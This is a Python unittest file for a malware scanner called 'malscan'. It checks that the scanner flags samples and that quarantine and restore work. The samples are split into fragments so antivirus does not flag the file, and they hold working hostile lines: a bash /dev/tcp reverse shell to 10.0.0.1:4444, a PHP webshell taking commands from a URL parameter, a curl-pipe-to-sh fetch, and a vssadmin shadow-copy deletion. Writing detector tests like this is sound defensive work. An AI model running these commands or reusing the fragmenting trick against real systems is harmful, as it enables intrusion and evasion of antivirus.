"""Tests for malscan. Malicious-looking samples are assembled at runtime from
fragments so this file itself isn't flagged by malscan or other antivirus."""

import os
import tempfile
import unittest
from unittest import mock

from malscan import quarantine
from malscan.scanner import Scanner

J = "".join
EICAR = J([r"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*"])

SAMPLES = {
    "eicar.com": (EICAR, "malicious", "hash_match"),
    "rev.sh": (J(["#!/bin/bash\n", "bash -i >& ", "/dev/tcp/10.0.0.1/4444 0>&1\n"]), "suspicious", "revshell_devtcp"),
    "shell.php": (J(["<?php ", "system(", "$_GET['c']); ?>"]), "suspicious", "php_webshell_input"),
    "miner.sh": (J(["#!/bin/sh\n./xm", "rig -o strat", "um+tcp://pool:3333\n", "curl http://x/y | ", "sh\n"]),
                 "malicious", "cryptominer"),
    "note.txt": (J(["Your files have been ", "encrypted. Pay 1 BTC in bit", "coin to decrypt them.\n",
                    "vssadmin delete ", "shadows /all /quiet\n"]), "malicious", "shadow_copy_delete"),
    "invoice.pdf.exe": ("MZ" + "\x00" * 200, "suspicious", "double_extension"),
    "photo.jpg": ("\x7fELF" + "\x00" * 200, "suspicious", "ext_mismatch"),
    "hello.py": ("print('hello world')\n", "clean", None),
    "readme.txt": ("Just some notes about the project.\n", "clean", None),
}


class ScannerTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        for name, (content, _, _) in SAMPLES.items():
            with open(os.path.join(self.tmp.name, name), "wb") as fh:
                fh.write(content.encode("latin-1"))
        self.scanner = Scanner()

    def tearDown(self):
        self.tmp.cleanup()

    def test_samples(self):
        report = self.scanner.scan([self.tmp.name], workers=2)
        by_name = {os.path.basename(r["path"]): r for r in report["results"]}
        self.assertEqual(len(by_name), len(SAMPLES))
        for name, (_, verdict, rule) in SAMPLES.items():
            res = by_name[name]
            with self.subTest(name=name):
                self.assertEqual(res["verdict"], verdict, res["findings"])
                if rule:
                    self.assertIn(rule, [f["id"] for f in res["findings"]])

    def test_quarantine_roundtrip(self):
        vault = os.path.join(self.tmp.name, "vault")
        with mock.patch.object(quarantine, "VAULT", vault), \
                mock.patch.object(quarantine, "INDEX", os.path.join(vault, "index.json")):
            path = os.path.join(self.tmp.name, "eicar.com")
            qid = quarantine.quarantine(path, "test")
            self.assertFalse(os.path.exists(path))
            # stored copy must not be detectable / runnable as-is
            self.assertEqual(self.scanner.scan_file(os.path.join(vault, qid + ".bin"))["verdict"], "clean")
            self.assertEqual(len(quarantine.list_items()), 1)
            quarantine.restore(qid)
            with open(path, "rb") as fh:
                self.assertEqual(fh.read(), EICAR.encode())
            self.assertEqual(quarantine.list_items(), [])


if __name__ == "__main__":
    unittest.main()
